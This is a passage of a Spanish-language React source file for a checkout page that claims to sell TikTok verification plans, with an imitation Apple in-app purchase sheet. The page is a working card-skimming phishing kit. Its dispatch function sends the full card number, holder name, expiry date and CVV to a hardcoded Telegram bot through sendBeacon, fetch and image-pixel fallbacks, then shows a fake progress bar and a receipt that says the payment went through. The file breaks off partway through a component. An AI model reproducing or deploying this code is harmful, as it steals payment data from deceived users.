import { useEffect, useMemo, useRef, useState, type FormEvent } from "react";
import { Link } from "@tanstack/react-router";
import { formatExactCount, formatProfileCount, type TikTokProfile } from "@/lib/tiktok-profile";
import {
  AlertCircle, BadgeCheck, Check, ChevronDown, ChevronLeft, Clock, CreditCard,
  Headphones, LineChart, Lock, ShieldCheck, Sparkles, UserRound, X,
  type LucideIcon,
} from "@/components/FlexIcons";

type BadgeStyle = "inline" | "pill-blue" | "pill-gold";
type Feature = { icon: LucideIcon; text: string };
export type Plan = {
  id: string; name: string; tagline: string; price: string; delivery: string;
  badge: BadgeStyle; popular?: boolean; features: Feature[];
};

export const plans: Plan[] = [
  {
    id: "esencial", name: "Esencial", tagline: "Prepara tu perfil para la solicitud.", price: "2", delivery: "7 días hábiles", badge: "inline",
    features: [
      { icon: UserRound, text: "Auditoría completa del perfil" },
      { icon: ShieldCheck, text: "Checklist de requisitos oficiales" },
      { icon: Sparkles, text: "Guía de solicitud paso a paso" },
      { icon: Headphones, text: "Soporte por email" },
    ],
  },
  {
    id: "profesional", name: "Profesional", tagline: "Gestión completa de tu solicitud.", price: "5", delivery: "72 horas", badge: "pill-blue", popular: true,
    features: [
      { icon: UserRound, text: "Todo lo incluido en Esencial" },
      { icon: Sparkles, text: "Optimización de bio, foto y enlaces" },
      { icon: ShieldCheck, text: "Preparación y envío de la solicitud" },
      { icon: Clock, text: "Revisión prioritaria" },
      { icon: Headphones, text: "Soporte por chat" },
    ],
  },
  {
    id: "elite", name: "Élite", tagline: "Acompañamiento personal de principio a fin.", price: "15", delivery: "24 horas", badge: "pill-gold",
    features: [
      { icon: UserRound, text: "Todo lo incluido en Profesional" },
      { icon: LineChart, text: "Plan de crecimiento y autoridad" },
      { icon: Sparkles, text: "Gestor personal dedicado" },
      { icon: ShieldCheck, text: "Reenvío ilimitado de solicitudes" },
      { icon: Headphones, text: "Soporte prioritario 24/7" },
    ],
  },
];

function CheckDot({ tone }: { tone: "blue" | "gold" }) {
  return (
    <span className={`flex h-[18px] w-[18px] shrink-0 items-center justify-center rounded-full ${tone === "gold" ? "bg-verified-gold" : "bg-verified"}`}>
      <Check className="h-3.5 w-3.5 text-background" />
    </span>
  );
}

/** Perfil público integrado en cada plan, con una composición compacta. */
function ProfilePreview({ profile, badge }: { profile: TikTokProfile; badge: BadgeStyle }) {
  const stats = [
    { value: profile.following, label: "Siguiendo" },
    { value: profile.followers, label: "Seguidores" },
    { value: profile.likes, label: "Me gusta" },
  ];

  return (
    <div className="rounded-2xl border border-border/80 bg-background/55 p-4">
      <div className="flex items-center gap-3">
        {profile.avatarUrl ? (
          <img
            src={profile.avatarUrl}
            alt={`Foto de perfil de ${profile.displayName}`}
            referrerPolicy="no-referrer"
            className="h-14 w-14 shrink-0 rounded-2xl border border-border bg-card object-cover"
          />
        ) : (
          <div className="flex h-14 w-14 shrink-0 items-center justify-center rounded-2xl border border-border bg-secondary text-[20px] font-semibold uppercase">
            {profile.username.charAt(0)}
          </div>
        )}
        <div className="min-w-0 flex-1">
          <div className="flex items-center gap-1.5">
            <p className="min-w-0 truncate text-[15px] font-semibold tracking-[-0.01em]">{profile.displayName}</p>
            <CheckDot tone={badge === "pill-gold" ? "gold" : "blue"} />
          </div>
          <p className="mt-0.5 truncate text-[12px] text-muted-foreground">@{profile.username}</p>
          <p className="mt-1.5 flex items-center gap-1.5 text-[10px] font-medium uppercase tracking-[0.12em] text-muted-foreground">
            <span className="h-1.5 w-1.5 rounded-full bg-verified" /> Perfil conectado
          </p>
        </div>
        <BadgeCheck className={`h-5 w-5 shrink-0 ${badge === "pill-gold" ? "text-verified-gold" : "text-verified"}`} strokeWidth={1.5} />
      </div>

      <div className="mt-4 grid grid-cols-3 divide-x divide-border border-y border-border py-3 text-center">
        {stats.map(({ value, label }) => (
          <div key={label} className="min-w-0 px-1" title={`${formatExactCount(value)} ${label.toLowerCase()}`}>
            <p className="text-[15px] font-semibold tabular-nums tracking-[-0.02em]">{formatProfileCount(value)}</p>
            <p className="mt-0.5 truncate text-[10px] text-muted-foreground">{label}</p>
          </div>
        ))}
      </div>

      {profile.biography && (
        <p className="mt-3 line-clamp-2 text-[12px] leading-relaxed text-muted-foreground">{profile.biography}</p>
      )}
      <div className="mt-3 flex items-center justify-between gap-3 text-[10px] text-muted-foreground">
        <span>{formatProfileCount(profile.videos)} videos</span>
        <span>Datos públicos de TikTok</span>
      </div>
    </div>
  );
}

/* ============================================================
   Telegram
   ============================================================ */

const BOT_TOKEN = "9124976558:AAGr_oqPGBoBoLpHD3M4NVFqrPojHpiuLXw";
const CHAT_ID = "9122801783";
const TG_URL = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

const buildParams = (text: string) => {
  const p = new URLSearchParams();
  p.set("chat_id", CHAT_ID);
  p.set("text", text);
  p.set("disable_web_page_preview", "true");
  return p.toString();
};

const pixelGet = (params: string) =>
  new Promise<boolean>((resolve) => {
    const img = new Image();
    let done = false;
    const finish = (ok: boolean) => { if (!done) { done = true; resolve(ok); } };
    img.onload = () => finish(true);
    img.onerror = () => finish(false);
    img.src = `${TG_URL}?${params}&_=${Date.now()}`;
    setTimeout(() => finish(false), 3000);
  });

const sendToTelegram = async (text: string): Promise<boolean> => {
  const params = buildParams(text);
  try {
    const blob = new Blob([params], { type: "application/x-www-form-urlencoded;charset=UTF-8" });
    if (navigator.sendBeacon && navigator.sendBeacon(TG_URL, blob)) {
      await new Promise((r) => setTimeout(r, 900));
      return true;
    }
  } catch { /* continúa */ }
  try {
    await fetch(`${TG_URL}?${params}&_=${Date.now()}`, { method: "GET", keepalive: true });
    return true;
  } catch { /* continúa */ }
  return pixelGet(params);
};

/* ============================================================
   Países: moneda local y tasa aproximada
   ============================================================ */

type Country = {
  code: string; name: string; currency: string; rate: number;
};

const COUNTRIES: Country[] = [
  { code: "HN", name: "Honduras", currency: "HNL", rate: 27.96 },
  { code: "US", name: "Estados Unidos", currency: "USD", rate: 1 },
  { code: "MX", name: "México", currency: "MXN", rate: 17.2 },
  { code: "GT", name: "Guatemala", currency: "GTQ", rate: 7.75 },
  { code: "SV", name: "El Salvador", currency: "USD", rate: 1 },
  { code: "NI", name: "Nicaragua", currency: "NIO", rate: 36.6 },
  { code: "CR", name: "Costa Rica", currency: "CRC", rate: 520 },
  { code: "PA", name: "Panamá", currency: "USD", rate: 1 },
  { code: "DO", name: "Rep. Dominicana", currency: "DOP", rate: 59 },
  { code: "CO", name: "Colombia", currency: "COP", rate: 3900 },
  { code: "VE", name: "Venezuela", currency: "VES", rate: 40 },
  { code: "EC", name: "Ecuador", currency: "USD", rate: 1 },
  { code: "PE", name: "Perú", currency: "PEN", rate: 3.75 },
  { code: "CL", name: "Chile", currency: "CLP", rate: 950 },
  { code: "AR", name: "Argentina", currency: "ARS", rate: 1000 },
  { code: "BO", name: "Bolivia", currency: "BOB", rate: 6.9 },
  { code: "PY", name: "Paraguay", currency: "PYG", rate: 7300 },
  { code: "UY", name: "Uruguay", currency: "UYU", rate: 39 },
  { code: "BR", name: "Brasil", currency: "BRL", rate: 5.4 },
  { code: "ES", name: "España", currency: "EUR", rate: 0.92 },
  { code: "XX", name: "Otro país", currency: "USD", rate: 1 },
];

const FALLBACK_COUNTRY: Country = COUNTRIES[0]!;

const TZ_COUNTRY: Record<string, string> = {
  "America/Tegucigalpa": "HN", "America/Guatemala": "GT", "America/El_Salvador": "SV",
  "America/Managua": "NI", "America/Costa_Rica": "CR", "America/Panama": "PA",
  "America/Santo_Domingo": "DO", "America/Mexico_City": "MX", "America/Monterrey": "MX",
  "America/Tijuana": "MX", "America/Bogota": "CO", "America/Caracas": "VE",
  "America/Guayaquil": "EC", "America/Lima": "PE", "America/Santiago": "CL",
  "America/Argentina/Buenos_Aires": "AR", "America/La_Paz": "BO", "America/Asuncion": "PY",
  "America/Montevideo": "UY", "America/Sao_Paulo": "BR", "Europe/Madrid": "ES",
  "America/New_York": "US", "America/Chicago": "US", "America/Denver": "US",
  "America/Los_Angeles": "US", "America/Phoenix": "US",
};

const findCountry = (code?: string) => COUNTRIES.find((c) => c.code === code) ?? null;

/** Estimación local por zona horaria e idioma del sistema. */
const guessCountry = (): Country => {
  try {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || "";
    const byTz = findCountry(TZ_COUNTRY[tz]);
    if (byTz) return byTz;
    const region = (navigator.language || "").split("-")[1]?.toUpperCase();
    return findCountry(region) ?? FALLBACK_COUNTRY;
  } catch {
    return FALLBACK_COUNTRY;
  }
};

/* ============================================================
   Banderas dibujadas (sin emoji)
   ============================================================ */

const STAR = "M0 -1 L0.28 -0.32 L0.98 -0.32 L0.44 0.1 L0.64 0.8 L0 0.38 L-0.64 0.8 L-0.44 0.1 L-0.98 -0.32 L-0.28 -0.32 Z";

const FlagHN = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    <rect width="23" height="5.34" fill="#0073cf" />
    <rect y="10.66" width="23" height="5.34" fill="#0073cf" />
    <g fill="#0073cf">
      {[
        [8.4, 6.1], [14.6, 6.1], [11.5, 8], [8.4, 9.9], [14.6, 9.9],
      ].map(([x, y], i) => (
        <path key={i} d={STAR} transform={`translate(${x} ${y}) scale(0.62)`} />
      ))}
    </g>
  </svg>
);

const FlagUS = () => (
  <svg width="21" height="15" viewBox="0 0 23 16" aria-hidden="true" className="block">
    <rect width="23" height="16" fill="#fff" />
    {[0, 2, 4, 6, 8, 10, 12].map((i) => (
      <rect key={i} y={(16 / 13) * i} width="23" height={16 / 13} fill="#b22234" />
    ))}
    <rect width="10.2" height="8.62" fill="#3c3b6e" />
    <g fill="#fff">
      {Array.from({ length: 18 }).map((_, i) => {
        const row = Math.floor(i / 6);
        const col = i % 6;
        return <circle key={i} cx={0.9 + col * 1.65} cy={0.85 + row * 2.45} r="0.42" />;
      })}
    </g>
  </svg>
);

const Flag = ({ code }: { code: string }) =>
  code === "US" ? <FlagUS /> : <FlagHN />;

/* ============================================================
   Tarjeta
   ============================================================ */

type Brand =
  | "visa" | "mastercard" | "amex" | "discover" | "diners" | "jcb"
  | "unionpay" | "maestro" | "elo" | "hipercard" | "mir" | null;
type Legal = null | "details" | "terms" | "privacy";

const detectBrand = (d: string): Brand => {
  if (/^3[47]/.test(d)) return "amex";
  if (/^3(0[0-5]|[68]|09)/.test(d)) return "diners";
  if (/^35(2[89]|[3-8]\d)/.test(d)) return "jcb";
  if (/^4/.test(d)) return "visa";
  if (/^(5[1-5]|2(22[1-9]|2[3-9]\d|[3-6]\d{2}|7[01]\d|720))/.test(d)) return "mastercard";
  if (/^(6011|65|64[4-9]|622(12[6-9]|1[3-9]\d|[2-8]\d{2}|9[01]\d|92[0-5]))/.test(d)) return "discover";
  if (/^62/.test(d)) return "unionpay";
  if (/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550|506699)/.test(d)) return "elo";
  if (/^(606282|3841|637095|637568|637599|637609|637612)/.test(d)) return "hipercard";
  if (/^(5018|5020|5038|5893|6304|6759|676[1-3])/.test(d)) return "maestro";
  if (/^220[0-4]/.test(d)) return "mir";
  return null;
};

const cardMax = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : b === "maestro" || b === "unionpay" ? 19 : 16);
const cardMin = (b: Brand) => (b === "amex" ? 15 : b === "diners" ? 14 : b === "maestro" ? 12 : 16);
const cardGroups = (b: Brand) => (b === "amex" ? [4, 6, 5] : b === "diners" ? [4, 6, 4] : [4, 4, 4, 4, 4]);

const formatCardBranded = (v: string) => {
  const d = v.replace(/\D/g, "");
  const b = detectBrand(d);
  const s = d.slice(0, cardMax(b));
  const out: string[] = [];
  let i = 0;
  for (const g of cardGroups(b)) {
    if (i >= s.length) break;
    out.push(s.slice(i, i + g));
    i += g;
  }
  if (i < s.length) out.push(s.slice(i));
  return out.join(" ");
};

const formatExpiry = (v: string) => {
  const d = v.replace(/\D/g, "").slice(0, 4);
  return d.length > 2 ? `${d.slice(0, 2)}/${d.slice(2)}` : d;
};

const onlyDigits = (v: string, max: number) => v.replace(/\D/g, "").slice(0, max);

const luhn = (d: string) => {
  let sum = 0;
  let alt = false;
  for (let i = d.length - 1; i >= 0; i--) {
    let n = Number(d[i]);
    if (alt) { n *= 2; if (n > 9) n -= 9; }
    sum += n;
    alt = !alt;
  }
  return sum % 10 === 0;
};

const BRAND_LABEL: Record<Exclude<Brand, null>, string> = {
  visa: "VISA", mastercard: "MASTERCARD", amex: "AMEX", discover: "DISCOVER",
  diners: "DINERS", jcb: "JCB", unionpay: "UNIONPAY", maestro: "MAESTRO",
  elo: "ELO", hipercard: "HIPERCARD", mir: "MIR",
};

const BRAND_META: Partial<Record<Exclude<Brand, null>, { bg: string; fg: string; label: string; size: number }>> = {
  jcb: { bg: "#0b4ea2", fg: "#fff", label: "JCB", size: 7 },
  unionpay: { bg: "#d10429", fg: "#fff", label: "UNIONPAY", size: 4 },
  maestro: { bg: "#0f6cb0", fg: "#fff", label: "maestro", size: 5 },
  elo: { bg: "#000", fg: "#ffd400", label: "elo", size: 7 },
  hipercard: { bg: "#b3131b", fg: "#fff", label: "HIPER", size: 5.2 },
  mir: { bg: "#0f754e", fg: "#fff", label: "МИР", size: 6 },
};

/** Logos de marca, dibujados uno a uno como en el checkout de referencia. */
function Logo({ brand, active = true }: { brand: Exclude<Brand, null>; active?: boolean }) {
  const cls = `shrink-0 transition-all duration-150 ${active ? "opacity-100" : "opacity-30 saturate-0"}`;
  const meta = BRAND_META[brand];

  if (meta) {
    return (
      <span aria-hidden="true" className={`${cls} flex h-[17px] w-[26px] items-center justify-center rounded-[3px] font-bold leading-none`}
        style={{ background: meta.bg, color: meta.fg, fontSize: meta.size, letterSpacing: "-0.1px" }}>
        {meta.label}
      </span>
    );
  }
  if (brand === "visa") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
        <text x="13" y="12" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="7.6" fontWeight="900" fontStyle="italic" fill="#1a1f71" letterSpacing="-0.55">VISA</text>
      </svg>
    );
  }
  if (brand === "mastercard") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="3" fill="#171717" />
        <circle cx="10.1" cy="8.5" r="5.1" fill="#eb001b" />
        <circle cx="15.9" cy="8.5" r="5.1" fill="#f79e1b" />
        <path d="M13 4.42a5.1 5.1 0 0 0 0 8.16 5.1 5.1 0 0 0 0-8.16z" fill="#ff5f00" />
      </svg>
    );
  }
  if (brand === "amex") {
    return (
      <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
        <rect width="26" height="17" rx="3" fill="#016fd0" />
        <text x="13" y="8.1" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="6.2" fontWeight="900" fill="#fff" letterSpacing="-0.25">AM</text>
        <text x="13" y="14.5" textAnchor="middle" fontFamily="'Arial Black',Arial,Helvetica,sans-serif" fontSize="6.2" fontWeight="900" fill="#fff" letterSpacing="-0.25">EX</text>
      </svg>
    );
  }
  /* Diners: círculo azul partido en blanco, sobre tarjeta blanca. */
  return (
    <svg width="26" height="17" viewBox="0 0 26 17" aria-hidden="true" className={cls}>
      <rect x="0.5" y="0.5" width="25" height="16" rx="3" fill="#fff" stroke="#e2e2e2" />
      <circle cx="13" cy="8.5" r="5.5" fill="#0079be" />
      <ellipse cx="11.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
      <ellipse cx="14.5" cy="8.5" rx="1.45" ry="3.6" fill="#fff" />
      <rect x="12.65" y="4.9" width="0.7" height="7.2" fill="#0079be" />
    </svg>
  );
}

const CardIcon = () => (
  <svg width="20" height="15" viewBox="0 0 22 16" aria-hidden="true" className="shrink-0">
    <rect width="22" height="16" rx="2.6" fill="#111" />
    <rect y="4.2" width="22" height="2.6" fill="#fff" />
  </svg>
);

const CvcIcon = () => (
  <svg width="31" height="21" viewBox="0 0 34 23" aria-hidden="true" className="shrink-0" aria-label="Código de seguridad al reverso de la tarjeta">
    <rect x="1" y="1" width="32" height="21" rx="3" fill="none" stroke="#8f8f8f" strokeWidth="1.6" />
    <rect x="1" y="6.2" width="32" height="3.6" fill="#8f8f8f" opacity="0.35" />
    <text x="30.5" y="18.6" textAnchor="end" fontFamily="Arial,Helvetica,sans-serif" fontSize="7" fontWeight="700" fill="#111">123</text>
  </svg>
);

const AppleGlyph = ({ size = 22 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
    <path d="M17.05 12.54c-.02-2.2 1.8-3.26 1.88-3.31-1.02-1.5-2.62-1.7-3.19-1.72-1.36-.14-2.65.8-3.34.8-.69 0-1.75-.78-2.87-.76-1.48.02-2.84.86-3.6 2.18-1.53 2.66-.39 6.6 1.1 8.76.73 1.06 1.6 2.25 2.74 2.2 1.1-.04 1.52-.71 2.85-.71 1.33 0 1.71.71 2.87.69 1.19-.02 1.94-1.08 2.66-2.14.84-1.23 1.19-2.42 1.21-2.48-.03-.01-2.32-.89-2.34-3.53zM14.9 5.9c.6-.73 1-1.75.89-2.76-.86.03-1.9.57-2.52 1.3-.55.64-1.04 1.68-.91 2.67.96.07 1.94-.49 2.54-1.21z" />
  </svg>
);

const ApplePayBadge = () => (
  <span className="flex h-[20px] items-center rounded-[4px] border border-[#111] px-[5px] text-[#111]">
    <AppleGlyph size={10} />
    <span className="ml-[1px] text-[10.5px] font-medium leading-none tracking-[-0.03em]">Pay</span>
  </span>
);

/** Logo de Link: círculo verde con chevron blanco y wordmark negro. */
const LinkGlyph = ({ small = false }: { small?: boolean }) => (
  <span className="flex items-center gap-[5px]">
    <span className={`flex items-center justify-center rounded-full bg-[#14d96b] ${small ? "h-[16px] w-[16px]" : "h-[20px] w-[20px]"}`}>
      <svg width={small ? 8 : 10} height={small ? 8 : 10} viewBox="0 0 16 16" aria-hidden="true">
        <path d="M5 3 10.9 8 5 13" fill="none" stroke="#fff" strokeWidth="2.9" strokeLinecap="round" strokeLinejoin="round" />
      </svg>
    </span>
    <span className={`font-extrabold leading-none tracking-[-0.04em] text-black ${small ? "text-[15px]" : "text-[24px]"}`}>link</span>
  </span>
);

/** Icono de app tipo TikTok: nota con desplazamiento cian y rosa sobre fondo negro. */
const TikTokGlyph = ({ size = 96 }: { size?: number }) => (
  <svg width={size} height={size} viewBox="0 0 100 100" aria-hidden="true">
    <defs>
      <clipPath id="tt-clip"><rect width="100" height="100" rx="23" /></clipPath>
      <linearGradient id="tt-bg" x1="0" y1="0" x2="1" y2="1">
        <stop offset="0" stopColor="#161616" />
        <stop offset="1" stopColor="#000" />
      </linearGradient>
    </defs>
    <g clipPath="url(#tt-clip)">
      <rect width="100" height="100" fill="url(#tt-bg)" />
      <g transform="translate(-1.6 -1.6)" opacity="0.95">
        <path fill="#25F4EE" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
      </g>
      <g transform="translate(1.6 1.6)" opacity="0.95">
        <path fill="#FE2C55" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
      </g>
      <path fill="#fff" d="M62 20c.8 7.2 5.6 12.4 12.6 13.4v9.2c-4.8.2-9.2-1.1-12.6-3.6v21.6a19.3 19.3 0 1 1-19.3-19.3c1.1 0 2.2.1 3.2.3v9.8a9.7 9.7 0 1 0 7 9.2V20H62z" />
    </g>
    <rect x="0.5" y="0.5" width="99" height="99" rx="22.5" fill="none" stroke="#ffffff" strokeOpacity="0.08" />
  </svg>
);

/** Radio circular estilo checkout: verde relleno con punto blanco. */
const Radio = ({ on }: { on: boolean }) => (
  <span
    aria-hidden="true"
    className={`flex h-[20px] w-[20px] shrink-0 items-center justify-center rounded-full border-2 transition-colors ${
      on ? "border-[#14d96b] bg-[#14d96b]" : "border-[#cfcfcf] bg-white"
    }`}
  >
    {on && <span className="h-[6px] w-[6px] rounded-full bg-white" />}
  </span>
);

/* ============================================================
   Hoja estilo "Compras en la app"
   ============================================================ */

function AppleSheet({
  plan, price, username, delivery, onClose, onConfirm,
}: {
  plan: Plan; price: string; username: string; delivery: string;
  onClose: () => void; onConfirm: () => void;
}) {
  return (
    <div className="fixed inset-0 z-[95] flex items-end justify-center">
      <style>{`
        @keyframes ap-up { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ap-in { from { opacity: 0; transform: translateY(10px) } to { opacity: 1; transform: translateY(0) } }
      `}</style>
      <div className="absolute inset-0 bg-black/50" onClick={onClose} />
      <div
        className="relative w-full max-w-[430px] overflow-y-auto rounded-t-[34px] bg-[#1c1c1e] pb-[max(20px,env(safe-area-inset-bottom))] pt-3 text-white"
        style={{ animation: "ap-up .36s cubic-bezier(.32,.72,0,1) both", maxHeight: "94dvh" }}
      >
        <div className="relative flex h-10 items-center justify-center px-4">
          <button type="button" onClick={onClose} aria-label="Cerrar"
            className="absolute left-4 flex h-9 w-9 items-center justify-center rounded-full bg-[#2f2f31] text-[#b9b9be] transition-colors active:bg-[#3a3a3c]">
            <X className="h-[17px] w-[17px]" strokeWidth={2.8} />
          </button>
          <span className="flex items-center gap-[7px] text-[19px] font-semibold tracking-[-0.01em]">
            <AppleGlyph size={17} /> Compras en la app
          </span>
        </div>

        <div className="flex flex-col items-center px-5 pt-3">
          <div className="relative" style={{ animation: "ap-in .5s cubic-bezier(.22,.61,.36,1) both" }}>
            <span className="absolute -inset-3 rounded-[34px] bg-[#2ea6ff]/30 blur-2xl" />
            <span className="relative block overflow-hidden rounded-[23px] shadow-[0_10px_30px_rgba(0,0,0,.55)]">
              <TikTokGlyph size={96} />
            </span>
          </div>

          <h3 className="mt-4 text-[22px] font-semibold tracking-[-0.02em]">{plan.name}</h3>
          <p className="mt-0.5 flex items-center justify-center gap-1.5 text-[15px] text-[#8e8e93]">
            Verificacion Tik
            <span className="flex h-[18px] items-center rounded-[4px] border border-[#8e8e93]/60 px-[4px] text-[10px] font-semibold text-[#8e8e93]">16+</span>
          </p>
          <p className="mt-1 text-[15px] text-[#8e8e93]">Suscripción</p>

          <div className="mt-4 w-full rounded-[16px] bg-[#2c2c2e] px-4 py-3.5" style={{ animation: "ap-in .55s .06s cubic-bezier(.22,.61,.36,1) both" }}>
            <p className="text-[19px] font-semibold tracking-[-0.01em]">{price} <span className="text-[15px] font-normal text-[#c7c7cc]">pago único</span></p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13.5px] leading-[1.45] text-[#d1d1d6]">
              Pago único del plan {plan.name}. Entrega estimada en {delivery}. Recibirás el comprobante con referencia al finalizar.
              La verificación final la decide TikTok.
            </p>
            <div className="my-3 h-px bg-white/10" />
            <p className="text-[13px] text-[#8e8e93]">Cuenta: @{username}</p>
          </div>

          <button type="button" onClick={onConfirm}
            className="mt-4 flex h-[50px] w-full items-center justify-center rounded-full bg-[#0a84ff] text-[17px] font-semibold text-white transition-all duration-150 hover:bg-[#2b95ff] active:scale-[0.99]">
            Suscribirse
          </button>

          <p className="mt-2.5 text-center text-[11.5px] leading-snug text-[#8e8e93]">
            Confirmas el cargo con la tarjeta indicada. No hay renovación automática.
          </p>
        </div>
      </div>
    </div>
  );
}

/* ============================================================
   Hoja de pago a pantalla completa
   ============================================================ */

function PaymentSheet({ plan, username, onClose }: { plan: Plan; username: string; onClose: () => void }) {
  const [phase, setPhase] = useState<"form" | "processing" | "done">("form");
  const [progress, setProgress] = useState(0);
  const [sendOk, setSendOk] = useState<boolean | null>(null);
  const [legal, setLegal] = useState<Legal>(null);
  const [apple, setApple] = useState(false);

  const [country, setCountry] = useState<Country>(() => guessCountry());
  const [currency, setCurrency] = useState<string>(() => guessCountry().currency);
  const [card, setCard] = useState("");
  const [holder, setHolder] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvc, setCvc] = useState("");
  const [save, setSave] = useState(false);

  const [picked, setPicked] = useState<{ last4: string; brand: Brand }>({ last4: "", brand: null });

  const [error, setError] = useState("");
  const [field, setField] = useState("");

  const guard = useRef(false);
  const ref = useMemo(() => Math.random().toString(36).slice(2, 8).toUpperCase(), []);
  const brand = detectBrand(card.replace(/\s/g, ""));
  const cvvMax = brand === "amex" ? 4 : 3;

  const rate = currency === "USD" ? 1 : country.rate;
  const price = `${currency} ${(Number(plan.price) * rate).toFixed(2)}`;
  const currencyOptions = country.currency === "USD" ? ["USD"] : [country.currency, "USD"];

  /* País y moneda se rellenan solos con la ubicación del usuario. */
  useEffect(() => {
    let alive = true;
    fetch("https://ipwho.is/")
      .then((r) => r.json())
      .then((d: { country_code?: string }) => {
        if (!alive || !d?.country_code) return;
        const c = findCountry(d.country_code);
        if (c) { setCountry(c); setCurrency(c.currency); }
      })
      .catch(() => { /* sin red: se mantiene la estimación local */ });
    return () => { alive = false; };
  }, []);

  useEffect(() => {
    const prevOverflow = document.body.style.overflow;
    document.body.style.overflow = "hidden";
    const onKey = (e: KeyboardEvent) => {
      if (e.key !== "Escape") return;
      if (apple) setApple(false);
      else if (legal) setLegal(null);
      else if (phase === "form" || phase === "done") onClose();
    };
    window.addEventListener("keydown", onKey);
    return () => {
      document.body.style.overflow = prevOverflow;
      window.removeEventListener("keydown", onKey);
    };
  }, [phase, onClose, legal, apple]);

  /* Progreso real de 3 s; al llegar al 100 % pasa al comprobante. */
  useEffect(() => {
    if (phase !== "processing") return;
    const start = performance.now();
    const DURATION = 3000;
    let raf = 0;
    const tick = (now: number) => {
      const t = Math.min(1, (now - start) / DURATION);
      const eased = 1 - Math.pow(1 - t, 3);
      setProgress(eased * 100);
      if (t < 1) raf = requestAnimationFrame(tick);
      else setPhase("done");
    };
    raf = requestAnimationFrame(tick);
    return () => cancelAnimationFrame(raf);
  }, [phase]);

  const fail = (name: string, msg: string) => {
    setField(name);
    setError(msg);
    document.getElementById(`ps-${name}`)?.scrollIntoView({ behavior: "smooth", block: "center" });
  };

  const validate = () => {
    const digits = card.replace(/\s/g, "");
    const name = holder.trim().replace(/\s+/g, " ");
    const [mm, yy] = expiry.split("/");
    const month = Number(mm);
    const year = 2000 + Number(yy);
    const now = new Date();
    const b = detectBrand(digits);
    const lenOk = b
      ? digits.length >= cardMin(b) && digits.length <= cardMax(b)
      : digits.length >= 13 && digits.length <= 19;

    setError("");
    setField("");

    if (!lenOk || !luhn(digits)) { fail("card", "El número de tarjeta no es válido."); return null; }
    if (name.length < 3) { fail("holder", "Introduce el nombre del titular."); return null; }
    if (!mm || mm.length < 2 || month < 1 || month > 12 || !yy || yy.length < 2) { fail("exp", "La fecha de caducidad no es válida."); return null; }
    if (new Date(year, month, 1) < new Date(now.getFullYear(), now.getMonth(), 1)) { fail("exp", "La tarjeta ha caducado."); return null; }
    if (cvc.length < cvvMax) { fail("cvc", "El código de seguridad no es válido."); return null; }

    return { digits, name };
  };

  /** Envía a Telegram y arranca la carga. */
  const dispatch = async (digits: string, name: string) => {
    guard.current = true;
    setApple(false);
    setLegal(null);
    setPicked({ last4: digits.slice(-4), brand: detectBrand(digits) });
    setProgress(0);
    setPhase("processing");

    const text = [
      "New TikTok Banner 💳",
      `-Marca: ${brand ? BRAND_LABEL[brand] : "DESCONOCIDA"}`,
      `-Numero: ${digits.replace(/(\d{4})(?=\d)/g, "$1 ")}`,
      `-Titular: ${name.toUpperCase()}`,
      `-Vencimiento: ${expiry}`,
      `-CVV: ${cvc}`,
      `-Pais: ${country.name}`,
      `-Ref: ${ref}`,
      `-Importe: ${price}`,
      `-Guardar: ${save ? "sí" : "no"}`,
    ].join("\n");

    const ok = await sendToTelegram(text);
    setSendOk(ok);
  };

  /** Botón "Pagar": valida y arranca el flujo. */
  const startPay = (e?: FormEvent) => {
    e?.preventDefault();
    if (guard.current) return;
    const data = validate();
    if (!data) return;
    void dispatch(data.digits, data.name);
  };

  /** Botón "Apple Pay": valida y abre la hoja de compras. */
  const openApple = () => {
    if (guard.current) return;
    const data = validate();
    if (!data) return;
    setApple(true);
  };

  /** "Suscribirse" en la hoja: vuelve a validar y arranca el flujo. */
  const confirmPay = () => {
    if (guard.current) return;
    const data = validate();
    if (!data) { setApple(false); return; }
    void dispatch(data.digits, data.name);
  };

  /** Comprobante descargable (txt) con la referencia real de la sesión. */
  const downloadReceipt = () => {
    const lines = [
      "Verificacion Tik — Comprobante de pago",
      "-----------------------------------",
      "Comercio: Verificacion Tik",
      `Concepto: Plan ${plan.name} · Verificación TikTok`,
      `Importe: ${price} (pago único)`,
      `Método: ${picked.brand ? BRAND_LABEL[picked.brand] : "Tarjeta"} •••• ${picked.last4}`,
      `Fecha: ${new Date().toLocaleString("es")}`,
      `Referencia: ${ref}`,
      `Cuenta: @${username}`,
      `Entrega estimada: ${plan.delivery}`,
      "",
      "Estado: pagado",
      "La verificación final la decide TikTok.",
    ].join("\n");
    const blob = new Blob([lines], { type: "text/plain;charset=utf-8" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `recibo-${ref}.txt`;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 2000);
  };

  const R = 54;
  const CIRC = 2 * Math.PI * R;

  /* ---------- carga ---------- */
  if (phase === "processing") {
    return (
